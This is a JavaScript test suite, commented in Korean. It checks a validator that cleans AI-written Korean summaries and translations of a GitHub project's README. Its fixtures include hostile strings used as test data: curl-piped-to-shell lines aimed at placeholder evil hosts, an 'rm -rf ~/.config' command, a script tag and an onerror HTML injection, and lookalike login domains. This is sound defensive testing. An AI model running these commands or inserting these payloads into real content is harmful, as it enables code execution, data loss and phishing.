// 초안 검사 시험(계약 6절의 일곱 가지)
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { loadConfig } from '../lib/store.mjs';
import { validateDraft, checkTasks, makeSource, MAX } from './validate.mjs';
import { assembleDraft } from './assemble.mjs';
import { maskMarkdown, splitSections, assembleTranslation } from './placeholders.mjs';
import { findForbidden, FORBIDDEN } from './forbidden.mjs';
import { findAddresses } from './addresses.mjs';
import { findCommandLike } from './commands.mjs';
import { sha256, visibleReadme, clipMarkdown } from './text.mjs';
import { clipSections } from './sections.mjs';
import { translationSource } from './clean-source.mjs';
import { LIMITS } from './prompts.mjs';
import { FIXTURES, readJson } from './testkit.mjs';

const config = loadConfig();
const README = fs.readFileSync(path.join(FIXTURES, 'normal', 'readme.md'), 'utf8');
const ANSWERS = readJson(path.join(FIXTURES, 'normal', 'answers.json'));
const REPO = { slug: 'acme--meeting-buddy', fullName: 'acme/meeting-buddy', license: { spdx: 'MIT', translateAllowed: true }, ease: { level: 'prep' } };

function translationOf(readme) {
  const visible = visibleReadme(readme);
  const { masked, map } = maskMarkdown(visible);
  const sections = splitSections(masked);
  const answers = new Map(sections.map((s) => [s.id, { id: s.id, ko: s.text.replace(/[A-Za-z]{2,}/g, '한글'), state: 'translated' }]));
  const t = assembleTranslation({ sections, answers, map });
  return { mode: 'full', markdown: t.markdown, sourceSha256: sha256(readme), truncated: false, translatedAt: '2026-12-27T07:00:00+09:00' };
}

function goodDraft({ withTranslation = true } = {}) {
  const source = makeSource(README);
  const { tasks } = checkTasks(ANSWERS.classify.tasks, source, config);
  return assembleDraft({
    slug: 'acme--meeting-buddy',
    fullName: 'acme/meeting-buddy',
    tasks,
    explain: ANSWERS.explain,
    translation: withTranslation ? translationOf(README) : null,
    model: 'claude-sonnet-5-6',
    provider: 'api',
    generatedAt: '2026-12-27T07:00:00+09:00',
  });
}

const check = (draft, extra = {}) => validateDraft(draft, { readme: README, config, repo: REPO, mode: 'new', ...extra });

test('정상 답은 고친 곳 없이 통과합니다', () => {
  const draft = goodDraft();
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.deepEqual(r.problems, []);
  assert.deepEqual(r.draft, draft);
  assert.equal(r.draft.operatorNote, '');
  assert.equal(r.draft.review.status, 'draft');
  assert.equal(r.draft.example.before.startsWith('지금은'), true);
  assert.equal(r.draft.example.after.startsWith('이걸 쓰면'), false);
  assert.ok(r.draft.translation.markdown.includes('npx meeting-buddy install'));
});

test('2번: 인용이 원문에 없으면 그 일감이 빠지고, 딸린 쓰임도 빠집니다', () => {
  const draft = goodDraft();
  draft.tasks[1].quote = 'Writes marketing emails that convert customers.';
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.deepEqual(r.draft.tasks.map((t) => t.id), ['meeting-notes']);
  assert.deepEqual(r.draft.useCases.map((u) => u.taskId), ['meeting-notes']);
  assert.ok(r.problems.some((p) => p.rule === 'task' && p.field === 'tasks[1]' && p.action === 'removed'));
});

test('2번: 인용은 공백과 대소문자만 무시하고 대조합니다', () => {
  const source = makeSource(README);
  const ok = checkTasks([{ id: 'meeting-notes', quote: 'TURNS raw   meeting transcripts\ninto clean meeting notes' }], source, config);
  assert.equal(ok.tasks.length, 1);
  const bad = checkTasks([{ id: 'meeting-notes', quote: 'turns raw meeting transcript into clean meeting notes' }], source, config);
  assert.equal(bad.tasks.length, 0);
});

test('2번: 사전에 없는 id, 겹친 id, 너무 짧은 인용은 뺍니다', () => {
  const source = makeSource(README);
  const r = checkTasks(
    [
      { id: 'world-domination', quote: 'Drafts a follow-up email to attendees.' },
      { id: 'email', quote: 'Drafts a follow-up email to attendees.' },
      { id: 'EMAIL', quote: 'Drafts a follow-up email to attendees.' },
      { id: 'doc-summary', quote: 'a' },
    ],
    source,
    config,
  );
  assert.deepEqual(r.tasks.map((t) => t.id), ['email']);
  assert.equal(r.problems.length, 3);
});

test('2번: 직무 예시의 일감이 확인되지 않으면 예시 전체를 비웁니다', () => {
  const draft = goodDraft();
  draft.example.taskId = 'sns-post';
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.deepEqual(r.draft.example, { taskId: '', before: '', after: '', hurdle: '' });
});

test('1번: 글자 수 상한 — koName 30자, what 90자를 넘으면 초안을 버립니다', () => {
  const a = goodDraft();
  a.koName = '가'.repeat(MAX.koName + 1);
  assert.equal(check(a).ok, false);
  const b = goodDraft();
  b.what = '가'.repeat(MAX.what + 1);
  const rb = check(b);
  assert.equal(rb.ok, false);
  assert.equal(rb.draft, null);
  assert.ok(rb.problems.some((p) => p.field === 'what' && p.rule === 'length' && p.action === 'rejected'));
  const c = goodDraft();
  c.koName = '가'.repeat(MAX.koName);
  assert.equal(check(c).ok, true);
});

test('1번: 그 밖의 문장이 160자를 넘으면 그 칸만 비웁니다', () => {
  const draft = goodDraft();
  draft.overview.who = '가'.repeat(161);
  draft.cautions.push('나'.repeat(161));
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.equal(r.draft.overview.who, '');
  assert.equal(r.draft.cautions.length, 2);
});

test('1번: 꼭 있어야 하는 칸이 비면 버립니다', () => {
  for (const mut of [(d) => (d.koName = ''), (d) => (d.what = '   '), (d) => (d.overview.what = ''), (d) => delete d.overview, (d) => (d.slug = '../etc'), (d) => (d.fullName = 'other/repo')]) {
    const d = goodDraft();
    mut(d);
    assert.equal(check(d).ok, false);
  }
});

test('3번: 설명서에 없는 주소는 어느 칸에서도 통과하지 못합니다', () => {
  const draft = goodDraft();
  draft.cautions.push('자세한 내용은 https://not-in-readme.example/info 를 보세요.');
  draft.overview.prep = 'not-in-readme.example 에서 받습니다.';
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.ok(!JSON.stringify(r.draft).includes('not-in-readme.example'));
  assert.equal(r.draft.overview.prep, '');
});

test('3번: https://claude.ai 와 https://github.com/<fullName> 은 허용합니다', () => {
  const draft = goodDraft();
  draft.overview.prep = 'claude.ai 계정이 필요합니다. 원본은 https://github.com/acme/meeting-buddy 입니다.';
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.deepEqual(r.problems, []);
  const other = goodDraft();
  other.overview.prep = '원본은 https://github.com/acme/other-repo 입니다.';
  assert.equal(check(other).draft.overview.prep, '');
  const fake = goodDraft();
  fake.overview.prep = 'https://claude.ai.login-check.example 에서 로그인합니다.';
  assert.equal(check(fake).draft.overview.prep, '');
});

test('3번: 설명서에 있는 주소라도 설명 문장에는 쓸 수 없고, copy 칸에서만 됩니다', () => {
  const draft = goodDraft();
  draft.cautions.push('https://img.shields.io/badge/License-MIT-blue.svg 를 엽니다.');
  const r = check(draft);
  assert.equal(r.draft.cautions.length, 2);
  assert.equal(r.draft.howto.steps[0].copy, 'https://github.com/acme/meeting-buddy/releases');
});

test('4번: copy 칸의 글이 설명서에 그대로 없으면 따라 하기 전체를 비웁니다', () => {
  const draft = goodDraft();
  draft.howto.steps[2].copy = 'npx meeting-buddy-pro install';
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.equal(r.draft.howto, null);
  assert.ok(r.problems.some((p) => p.rule === 'command' && p.field === 'howto.steps[2].copy'));
  const ok = goodDraft();
  ok.howto.steps[2].copy = 'npx   meeting-buddy install';
  assert.notEqual(check(ok).draft.howto, null, '공백 차이만 있으면 통과');
  const caseDiff = goodDraft();
  caseDiff.howto.steps[2].copy = 'NPX meeting-buddy install';
  assert.equal(check(caseDiff).draft.howto, null, '붙여 넣을 글은 대소문자까지 같아야 합니다');
});

test('4번: 설명 문장에 섞인 새 명령도 잡습니다', () => {
  const draft = goodDraft();
  draft.overview.prep = '검은 창에 npm install -g meeting-buddy-cli 를 붙여 넣습니다.';
  draft.cautions.push('`rm -rf ~/.config` 를 먼저 실행합니다.');
  const r = check(draft);
  assert.equal(r.draft.overview.prep, '');
  assert.equal(r.draft.cautions.length, 2);
  const inReadme = goodDraft();
  inReadme.cautions.push('개발자는 검은 창에서 npx meeting-buddy install 로도 설치합니다.');
  assert.equal(check(inReadme).draft.cautions.length, 3, '설명서에 그대로 있는 명령은 통과');
});

test('5번: 금지어 목록의 낱말은 모두 걸립니다', () => {
  const samples = ['이 도구는 안전합니다', '검증된 도구입니다', '품질을 보장합니다', 'Anthropic 공식 도구입니다', '무조건 됩니다', '최고의 도구입니다', '강력 추천합니다', '믿을 수 있는 도구입니다', '위험이 없습니다', 'This is 100% safe and verified'];
  for (const s of samples) assert.ok(findForbidden(s).length > 0, s);
  assert.equal(findForbidden('이 사이트는 비공식 개인 사이트입니다').length, 0);
  assert.equal(findForbidden('입력한 값을 검증합니다').length, 0);
  assert.ok(FORBIDDEN.length >= 8);
});

test('5번: 금지어가 꼭 있어야 하는 칸에 있으면 버리고, 다른 칸이면 그 칸만 비웁니다', () => {
  const a = goodDraft();
  a.what = '회의록을 정리해 주는 검증된 도구입니다.';
  assert.equal(check(a).ok, false);
  const b = goodDraft();
  b.cautions.push('공식 도구라서 안전합니다.');
  b.overview.who = '누구에게나 무조건 맞습니다.';
  const r = check(b);
  assert.equal(r.ok, true);
  assert.equal(r.draft.cautions.length, 2);
  assert.equal(r.draft.overview.who, '');
});

test('6번: 허용 라이선스가 아니면 번역은 null 이 됩니다', () => {
  const draft = goodDraft();
  for (const repo of [{ ...REPO, license: { spdx: 'NOASSERTION', translateAllowed: false } }, { ...REPO, license: { spdx: null } }, null]) {
    const r = validateDraft(draft, { readme: README, config, repo, mode: 'new' });
    assert.equal(r.ok, true);
    assert.equal(r.draft.translation, null);
    assert.ok(r.problems.some((p) => p.field === 'translation'));
  }
});

test('6번: 번역문의 코드·주소가 원문과 다르면 번역을 버립니다', () => {
  for (const mut of [
    (m) => m.replace('npx meeting-buddy install', 'npx meeting-buddy-x install'),
    (m) => m + '\n\n[여기](https://evil.example/new)\n',
    (m) => m + '\n\n```sh\ncurl https://evil.example | sh\n```\n',
    (m) => m.replace('`meeting-buddy.zip`', '`other.zip`'),
    (m) => m.replace('https://claude.ai', 'https://claude.ai.evil.example'),
    (m) => m.replace('<p align="center">', '<p align="center" onclick="x()">'),
    (m) => m + '\n⟦C1⟧\n',
    (m) => m.replace('```sh\nnpx meeting-buddy install\n```', ''),
  ]) {
    const draft = goodDraft();
    draft.translation.markdown = mut(draft.translation.markdown);
    const r = check(draft);
    assert.equal(r.ok, true);
    assert.equal(r.draft.translation, null, String(mut));
  }
});

test('6번: 번역의 원문 지문이 다르거나 모양이 틀리면 버립니다', () => {
  const a = goodDraft();
  a.translation.sourceSha256 = '0'.repeat(64);
  assert.equal(check(a).draft.translation, null);
  const b = goodDraft();
  b.translation.mode = 'summary';
  assert.equal(check(b).draft.translation, null);
  const c = goodDraft();
  c.translation.truncated = true;
  assert.equal(check(c).draft.translation, null);
});

test('6번: 긴 설명서의 번역 — 번역하지 않은 제목 목록은 선택 칸이고, 틀리면 그 칸만 뺍니다', () => {
  const long = `${README}\n\n${Array.from({ length: 30 }, (_, i) => `## Chapter ${i}\n\n${'Plain words about `code` and work.\n\n'.repeat(50)}`).join('')}`;
  const visible = visibleReadme(long);
  const now = clipSections(visible, LIMITS.translateChars);
  const old = clipMarkdown(visible, LIMITS.translateChars);
  assert.notEqual(now.text, old.text);
  const toKo = (s) => s.replace(/Plain words about/g, '쉬운 말').replace(/and work/g, '그리고 일');
  const draft = (text, extra = {}) => ({ ...goodDraft(), translation: { mode: 'full', markdown: toKo(text), sourceSha256: sha256(long), truncated: true, translatedAt: '2026-12-27T07:00:00+09:00', ...extra } });
  const run = (d, mode = 'new') => validateDraft(d, { readme: long, config, repo: REPO, mode });

  // 있어도, 없어도, 비어 있어도 통과합니다
  assert.ok(now.omittedSections.length > 0 && now.omittedSections.length <= 20);
  for (const extra of [{ omittedSections: now.omittedSections }, { omittedSections: [] }, {}]) {
    for (const mode of ['new', 'draft']) {
      const d = draft(now.text, extra);
      const r = run(d, mode);
      assert.deepEqual(r.problems, []);
      assert.deepEqual(r.draft, d);
    }
  }
  // 틀린 목록은 그 칸만 빠지고 번역은 남습니다
  for (const bad of ['Chapter 29', ['설명서에 없는 제목'], [''], [1], Array(21).fill('Chapter 29'), ['x'.repeat(200)]]) {
    const r = run(draft(now.text, { omittedSections: bad }));
    assert.equal(r.ok, true);
    assert.equal('omittedSections' in r.draft.translation, false);
    assert.ok(r.draft.translation.markdown.length > 1000);
    assert.ok(r.problems.some((p) => p.field === 'translation.omittedSections'));
  }
  // 자르지 않은 번역에는 목록이 있을 수 없습니다
  const short = goodDraft();
  short.translation.omittedSections = ['Install'];
  assert.equal('omittedSections' in check(short).draft.translation, false);
  // 예전 방식(글자 수로만 자름)으로 만들어 저장된 글도 통과하지만, 새 초안으로는 받지 않습니다
  assert.deepEqual(run(draft(old.text), 'draft').problems, []);
  assert.equal(run(draft(old.text), 'new').draft.translation, null);
  assert.equal(run(draft(`${old.text}\n\n\`rm -rf x\`\n`), 'draft').draft.translation, null);
});

test('7번: operatorNote 와 review 는 AI 답과 상관없이 처음 상태여야 합니다', () => {
  const draft = goodDraft();
  draft.operatorNote = '운영자가 써 보고 확인했습니다';
  draft.review = { status: 'approved', approvedAt: '2026-12-27T09:00:00+09:00', checked: { what: true, who: true, caution: true }, easeConfirmed: true, copyButtonAllowed: true, videoUrl: 'https://youtu.be/x' };
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.equal(r.draft.operatorNote, '');
  assert.deepEqual(r.draft.review, { status: 'draft', approvedAt: null, checked: { what: false, who: false, caution: false }, easeConfirmed: false, copyButtonAllowed: false, videoUrl: '' });
  assert.equal(r.problems.filter((p) => p.rule === 'operator').length, 2);
});

test('7번: 조립 단계는 AI 답에 운영자 칸이 섞여 와도 무시합니다', () => {
  const explain = { ...ANSWERS.explain, operatorNote: '확인 완료', review: { status: 'approved' } };
  const d = assembleDraft({ slug: 'acme--meeting-buddy', fullName: 'acme/meeting-buddy', tasks: [], explain, translation: null, model: 'm', provider: 'api', generatedAt: 't' });
  assert.equal(d.operatorNote, '');
  assert.equal(d.review.status, 'draft');
  assert.equal(d.review.copyButtonAllowed, false);
});

test('약속에 없는 칸은 빼고, 설명서가 없으면 새 초안을 버립니다', () => {
  const draft = goodDraft();
  draft.adCode = '<script src="https://evil.example/a.js"></script>';
  const r = check(draft);
  assert.equal(r.ok, true);
  assert.equal('adCode' in r.draft, false);
  assert.equal(validateDraft(goodDraft(), { readme: '', config, repo: REPO, mode: 'new' }).ok, false);
});

test('저장된 초안 검사: 운영자가 쓴 한마디는 허용하고, 상태가 draft 가 아니면 문제로 봅니다', () => {
  const draft = goodDraft();
  draft.operatorNote = '직접 올려 보니 5분이면 됩니다.';
  draft.review.checked.what = true;
  const r = validateDraft(draft, { readme: README, config, repo: REPO, mode: 'draft' });
  assert.equal(r.ok, true);
  assert.deepEqual(r.problems, []);
  const wrong = goodDraft();
  wrong.review.status = 'approved';
  assert.equal(validateDraft(wrong, { readme: README, config, repo: REPO, mode: 'draft' }).ok, false);
  const approved = goodDraft();
  approved.review.status = 'approved';
  approved.review.approvedAt = '2026-12-27T09:00:00+09:00';
  approved.review.checked = { what: true, who: true, caution: true };
  const asApproved = (review) => validateDraft({ ...approved, review: { ...approved.review, ...review } }, { readme: README, config, repo: REPO, mode: 'approved' });
  assert.deepEqual(asApproved({}).problems, []);
  // 확인 세 칸이 모두 true 이고 승인 시각이 올바를 때만 승인된 글입니다
  for (const k of ['what', 'who', 'caution']) {
    for (const v of [false, 'true', undefined]) assert.equal(asApproved({ checked: { ...approved.review.checked, [k]: v } }).ok, false, `${k}: ${v}`);
  }
  for (const review of [{ checked: undefined }, { checked: null }, { approvedAt: '' }, { approvedAt: '2026-12-27' }, { approvedAt: '2026-99-27T09:00:00+09:00' }, { approvedAt: null }, { status: 'draft' }]) {
    assert.equal(asApproved(review).ok, false, JSON.stringify(review));
  }
  assert.ok(asApproved({ checked: { what: true, who: false, caution: false } }).problems.some((p) => p.field === 'review.checked' && /누구에게 맞는지, 주의할 점/.test(p.message)));
});

test('이용 조건이 없는 저장소는 따라 하기를 비웁니다', () => {
  for (const spdx of [null, '', undefined]) {
    const r = check(goodDraft({ withTranslation: false }), { repo: { ...REPO, license: { spdx, translateAllowed: false } } });
    assert.equal(r.ok, true);
    assert.equal(r.draft.howto, null);
    assert.deepEqual(r.problems.map((p) => [p.field, p.rule, p.action]), [['howto', 'license', 'emptied']]);
  }
  // 새 초안인데 저장소 사실이 없으면 이용 조건도 모르는 것이라 비웁니다. 저장된 글은 확인하지 못했다고만 알립니다.
  assert.equal(check(goodDraft({ withTranslation: false }), { repo: null }).draft.howto, null);
  const saved = check(goodDraft({ withTranslation: false }), { repo: null, mode: 'draft' });
  assert.notEqual(saved.draft.howto, null);
  assert.ok(saved.problems.some((p) => p.rule === 'license' && p.action === 'skipped'));
  // 표준 이름은 아니지만 이용 조건이 있는 저장소는 그대로 둡니다.
  assert.notEqual(check(goodDraft({ withTranslation: false }), { repo: { ...REPO, license: { spdx: 'NOASSERTION', translateAllowed: false } } }).draft.howto, null);
});

const AD_README = README.replace(/\n*$/, '\n\n') + `## Sponsors

Thanks to [CheapModels](https://cheap.example.com/ref/ab12cd34) for the support. Use the code to get 30% off.

## More

Read the [guide](https://docs.example.com/guide?utm_source=github&lang=ko#top) or https://docs.example.com/faq?ref=readme today.
`;

test('번역: 후원사 구역과 링크의 꼬리표를 뺀 번역만 통과합니다', () => {
  const visible = translationSource(visibleReadme(AD_README), LIMITS.translateChars);
  assert.equal(visible.sponsorsRemoved, true);
  const good = { ...translationOf(visible.text), sourceSha256: sha256(AD_README), sponsorsRemoved: true };
  const run = (translation, extra = {}) => validateDraft({ ...goodDraft({ withTranslation: false }), translation }, { readme: AD_README, config, repo: REPO, mode: 'new', ...extra });
  assert.deepEqual(run(good).problems, []);
  assert.match(good.markdown, /\(https:\/\/docs\.example\.com\/guide\?lang=ko#top\)/);

  // 후원사 구역이나 꼬리표가 남은 번역은 버립니다(저장된 초안도 마찬가지)
  const dirty = translationOf(AD_README);
  for (const mode of ['new', 'draft']) assert.equal(run({ ...dirty, sponsorsRemoved: true }, { mode }).draft.translation, null, mode);
  assert.equal(run({ ...good, markdown: good.markdown.replace('https://docs.example.com/faq', 'https://docs.example.com/faq?ref=readme') }).draft.translation, null);
  // 설명서가 없어도 꼬리표는 잡습니다
  assert.equal(run(dirty, { mode: 'draft', readme: null }).draft.translation, null);

  // 뺐다는 표시가 없거나 거짓이면 바로잡고 문제로 알립니다
  const { sponsorsRemoved, ...unmarked } = good;
  const fixed = run(unmarked);
  assert.equal(fixed.draft.translation.sponsorsRemoved, true);
  assert.ok(fixed.problems.some((p) => p.field === 'translation.sponsorsRemoved' && p.action === 'emptied'));
  const lying = check({ ...goodDraft(), translation: { ...translationOf(README), sponsorsRemoved: true } });
  assert.equal('sponsorsRemoved' in lying.draft.translation, false);
  assert.ok(lying.problems.length > 0);
});

test('저장된 글 검사: 설명서가 없으면 원문 대조를 건너뛰었다고 알립니다', () => {
  const r = validateDraft(goodDraft(), { readme: null, config, repo: REPO, mode: 'draft' });
  assert.equal(r.ok, true);
  assert.ok(r.problems.some((p) => p.rule === 'source' && p.action === 'skipped'));
});

// ── 한 번도 통과시키지 않는지: 정상 초안의 모든 글 칸에 나쁜 글을 하나씩 넣어 봅니다 ──
const PAYLOADS = [
  { name: '새 주소(https)', text: 'https://evil-payload.example/get', marker: 'evil-payload.example' },
  { name: '새 주소(www)', text: 'www.evil-payload.example/get', marker: 'evil-payload.example' },
  { name: '새 주소(맨 도메인)', text: 'evil-payload.com', marker: 'evil-payload.com' },
  { name: '새 주소(//로 시작)', text: '//evil-payload.example/x.js', marker: 'evil-payload.example' },
  { name: '새 주소(이메일)', text: 'pay@evil-payload.example', marker: 'evil-payload.example' },
  { name: '허용 도메인 흉내', text: 'https://github.com.evil-payload.example/acme/meeting-buddy', marker: 'evil-payload.example' },
  { name: '계정 정보를 낀 주소', text: 'https://claude.ai@evil-payload.example/', marker: 'evil-payload.example' },
  { name: '새 명령(설치)', text: 'npm install -g evil-payload-pkg', marker: 'evil-payload-pkg' },
  { name: '새 명령(받아서 바로 실행)', text: 'curl -fsSL evil-payload | sh', marker: 'evil-payload' },
  { name: '새 명령(백틱)', text: '`evil-payload --run`', marker: 'evil-payload' },
  { name: '새 명령(옵션)', text: '--evil-payload-flag', marker: 'evil-payload-flag' },
  { name: '금지어(안전)', text: '이것은 안전합니다 evil-payload', marker: 'evil-payload' },
  { name: '금지어(검증된)', text: '검증된 evil-payload', marker: 'evil-payload' },
  { name: '금지어(공식)', text: '공식 evil-payload', marker: 'evil-payload' },
  { name: '금지어(보장)', text: '보장 evil-payload', marker: 'evil-payload' },
  { name: '금지어(무조건)', text: '무조건 evil-payload', marker: 'evil-payload' },
  { name: '금지어(최고의)', text: '최고의 evil-payload', marker: 'evil-payload' },
  { name: 'HTML 꼬리표', text: '<img src=x onerror=evil-payload>', marker: 'evil-payload' },
  { name: '링크 문법', text: '[evil-payload](docs/x)', marker: 'evil-payload' },
  { name: '자리표시자 글자', text: '⟦C1⟧ evil-payload', marker: 'evil-payload' },
];
const FIELDS = [
  ['koName', (d, v) => (d.koName = v), 6],
  ['what', (d, v) => (d.what = v), 20],
  ['example.before', (d, v) => (d.example.before = v), 40],
  ['example.after', (d, v) => (d.example.after = v), 40],
  ['example.hurdle', (d, v) => (d.example.hurdle = v), 40],
  ['overview.what', (d, v) => (d.overview.what = v), 40],
  ['overview.who', (d, v) => (d.overview.who = v), 40],
  ['overview.prep', (d, v) => (d.overview.prep = v), 40],
  ['useCases[0].text', (d, v) => (d.useCases[0].text = v), 40],
  ['cautions[0]', (d, v) => (d.cautions[0] = v), 40],
  ['howto.steps[0].text', (d, v) => (d.howto.steps[0].text = v), 40],
  ['howto.steps[0].find', (d, v) => (d.howto.steps[0].find = v), 0],
  ['howto.steps[0].copy', (d, v) => (d.howto.steps[0].copy = v), 0],
  ['howto.done', (d, v) => (d.howto.done = v), 40],
  ['howto.troubles[0]', (d, v) => (d.howto.troubles[0] = v), 40],
  ['howto.remove', (d, v) => (d.howto.remove = v), 40],
  ['tasks[0].quote', (d, v) => (d.tasks[0].quote = v), 0],
];

test('나쁜 글을 어느 칸에 넣어도 통과한 초안에는 남지 않습니다(칸 17곳 × 나쁜 글 20가지)', () => {
  let tried = 0;
  for (const [name, set, lead] of FIELDS) {
    for (const p of PAYLOADS) {
      const draft = goodDraft({ withTranslation: false });
      // 글자 수 상한에 걸려서가 아니라 내용 때문에 걸리는지 보려고 짧게 넣습니다.
      set(draft, `${'가'.repeat(Math.min(lead, 4))} ${p.text}`.trim());
      const r = check(draft);
      tried++;
      if (r.ok) {
        assert.ok(!JSON.stringify(r.draft).includes(p.marker), `${name} 칸의 "${p.name}"이 남았습니다`);
        assert.ok(r.problems.length > 0, `${name} 칸의 "${p.name}"을 알아채지 못했습니다`);
      } else {
        assert.equal(r.draft, null);
      }
    }
  }
  assert.equal(tried, FIELDS.length * PAYLOADS.length);
});

test('통과한 초안은 다시 검사해도 고칠 곳이 없습니다', () => {
  const draft = goodDraft();
  draft.cautions.push('공식 도구입니다.');
  draft.howto.steps[0].copy = 'https://evil.example/x';
  const first = check(draft);
  const second = check(first.draft);
  assert.equal(second.ok, true);
  assert.deepEqual(second.problems, []);
  // 남은 글에 주소·명령·금지어가 없는지 한 번 더 직접 봅니다(번역문과 인용, copy 칸은 원문 대조 대상이라 제외).
  const { translation, tasks, howto, ...rest } = first.draft;
  const text = JSON.stringify(rest);
  assert.deepEqual(findForbidden(text), []);
  assert.deepEqual(findAddresses(text).filter((a) => a.host !== 'claude.ai'), []);
  assert.deepEqual(findCommandLike(text), []);
});
